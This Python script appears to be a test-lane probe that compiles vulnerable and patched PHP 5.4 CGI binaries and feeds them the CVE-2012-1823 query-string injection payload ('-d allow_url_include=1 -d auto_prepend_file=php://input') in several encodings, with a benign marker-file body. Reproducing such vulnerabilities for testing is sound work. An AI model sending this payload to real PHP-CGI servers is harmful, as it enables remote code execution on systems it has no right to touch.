#!/usr/bin/env python3
"""Empirical probe for the CVE-2012-1823 interface (diagnostic, not evidence).

Compiles the pinned 5.4.1 and 5.4.2 CGI SAPIs from the same digested museum
sources the artifact lane uses, then drives both with every plausible
encoding of the query-string/argv boundary until the -d injection highlights
where options enter: raw argv tokens, server-split argv, or some
environment merge. The output is the mechanism, printed, so the lane-L2
gateway can mirror the real one instead of a guessed one.
"""

import json
import os
from pathlib import Path
import shlex
import shutil
import subprocess
import sys
import tempfile

ROOT = Path(__file__).resolve().parents[2]
ARTIFACTS = json.loads((ROOT / "tests/kvm/artifacts.json").read_text())
ORG = b'<?php file_put_contents("/tmp/p1823", "probe");'
SCR = Path("/tmp/p1823")

def build(pin, workdir):
    entry = ARTIFACTS[pin]
    tarball = workdir / (pin + ".tar.gz")
    subprocess.run(["curl", "-s", "-o", str(tarball), entry["url"]], check=True, timeout=300)
    digest = subprocess.run(["sha256sum", str(tarball)], capture_output=True, text=True, check=True).stdout.split()[0]
    if digest != entry["sha256"]:
        raise SystemExit(f"{pin}: source digest mismatch: {digest} != {entry['sha256']}")
    subprocess.run(["tar", "-xzf", str(tarball), "-C", str(workdir)], check=True)
    source = workdir / ('php-' + entry["version"].split("-")[0].lstrip("php"))
    configure = ["./configure", "--without-pear", "--without-openssl",
                 "--without-pcre-regex", "--disable-all", "--enable-cgi"]
    step = subprocess.run(configure, cwd=source, capture_output=True, text=True, timeout=1800)
    if step.returncode != 0:
        raise SystemExit(f"{pin}: configure failed: {step.stderr[-1500:]}")
    step = subprocess.run(["make", "-j2", "sapi/cgi/php-cgi"], cwd=source,
                          capture_output=True, text=True, timeout=3600)
    if step.returncode != 0:
        raise SystemExit(f"{pin}: make failed: {step.stderr[-1500:]}")
    binary = source / "sapi/cgi/php-cgi"
    return binary

SCRIPT = Path("/tmp/p1823-scenario.php")
SCRIPT.write_bytes(b"<?php echo 'app-ok';")

def trial(mark, path, argv_after, env, stdin=b""):
    env = dict(env)
    env["PATH"] = os.environ.get("PATH", "/usr/bin:/bin")
    deadline_env = {"LC_ALL": "C"}
    full = {**env, **deadline_env}
    if SCR.exists():
        SCR.unlink()
    proc = subprocess.run([str(path)] + argv_after, env=full, input=stdin,
                          capture_output=True, timeout=20)
    fired = SCR.exists() and SCR.read_bytes() == b"probe"
    print(f"[{mark}] argv={argv_after} env(Query)={env.get('QUERY_STRING','<unset>')[:80]!r} "
          f"rc={proc.returncode} out={proc.stdout[:60]!r} fired={fired}")
    return fired

def main():
    try:
        os.kill(1, 0)
    except PermissionError:
        pass
    if platform_guard():
        return
    with tempfile.TemporaryDirectory(prefix="p1823-build-") as name:
        d = Path(name)
        vulnerable = build("php-cgi-5.4.1", d)
        control = build("php-cgi-5.4.2", d)
        print("built", vulnerable, control)

        base = {"GATEWAY_INTERFACE": "CGI/1.1", "REQUEST_METHOD": "POST",
                "REDIRECT_STATUS": "200", "SCRIPT_NAME": "/bin/scenario.php",
                "SCRIPT_FILENAME": str(SCRIPT),
                "CONTENT_LENGTH": str(len(ORG)), "CONTENT_TYPE": "application/x-php"}
        VULN_QUERY = "-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input"
        ENC_FREE = "-d+allow_url_include+1+-d+auto_prepend_file+php://input"

        # 1. encoded query in env, plain argv: does php ever merge env into argv?
        trial("A1 env=enc, argv=script", vulnerable, [str(SCRIPT)], {**base, "QUERY_STRING": VULN_QUERY}, ORG)
        # 2. raw argv tokens, '+'-separated, undecoded
        trial("B1 argv raw tokens", vulnerable, [str(SCRIPT)] + VULN_QUERY.split("+"), {**base}, ORG)
        # 3. single raw token
        trial("B2 argv one token", vulnerable, [str(SCRIPT), VULN_QUERY], {**base}, ORG)
        # 4. server-split + decoded tokens
        decoded = ["-d", "allow_url_include=1", "-d", "auto_prepend_file=php://input"]
        trial("B3 argv decoded tokens", vulnerable, [str(SCRIPT)] + decoded, {**base}, ORG)
        # 5. '='-free decoded payload, decoded tokens
        trial("B4 argv decoded, = free", vulnerable, [str(SCRIPT), "-d", "allow_url_include", "1",
                                                      "-d", "auto_prepend_file", "php://input"],
              {**base}, ORG)
        # control differential on the same forms that fired above are re-planned
        # after the vulnerable form is known.
        trial("A2 control env=enc", control, [str(SCRIPT)], {**base, "QUERY_STRING": VULN_QUERY}, ORG)

def platform_guard():
    import platform
    if platform.system() != "Linux":
        print("probe requires Linux (same runner family as the KVM lane)")
        return True
    return False

if __name__ == "__main__":
    main()
